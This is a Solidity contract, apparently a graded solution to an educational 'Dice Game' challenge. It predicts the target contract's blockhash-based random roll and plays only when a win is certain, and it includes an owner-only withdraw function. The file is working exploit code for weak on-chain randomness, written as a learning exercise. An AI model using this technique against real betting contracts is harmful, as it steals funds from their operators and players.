pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    DiceGame public diceGame;

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    // Implement the `withdraw` function to transfer Ether from the rigged contract to a specified address.
    function withdraw(address _addr, uint256 _amount) public onlyOwner {
        (bool sent,) = _addr.call{value: _amount}("");
        require(sent, "Failed to send Ether");
    }

    // Create the `riggedRoll()` function to predict the randomness in the DiceGame contract and only initiate a roll when it guarantees a win.
    function riggedRoll() public payable {
        console.log("Rigged Roll");
        //address(this).balance >= .002 ether
        if (address(this).balance < 0.002 ether) {
            revert("RiggedRoll is not enough Ether");
        }
        //  if the outcome will be a winner, call rollTheDice() on the DiceGame contract.
        // 预测随机数
        // 先获取nonce值，确保在同一个交易中使用相同的nonce
        uint256 currentNonce = diceGame.nonce();
        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), currentNonce));
        uint256 roll = uint256(hash) % 16;
        console.log("\t", "   Dice Game Roll:", roll);
        if (roll <= 5) {
            diceGame.rollTheDice{value: 0.002 ether}();
        } else {
            revert("Roll is greater than 5, not executing");
        }
    }

    // Include the `receive()` function to enable the contract to receive incoming Ether.
    receive() external payable {
        console.log("Received Ether");
    }
}
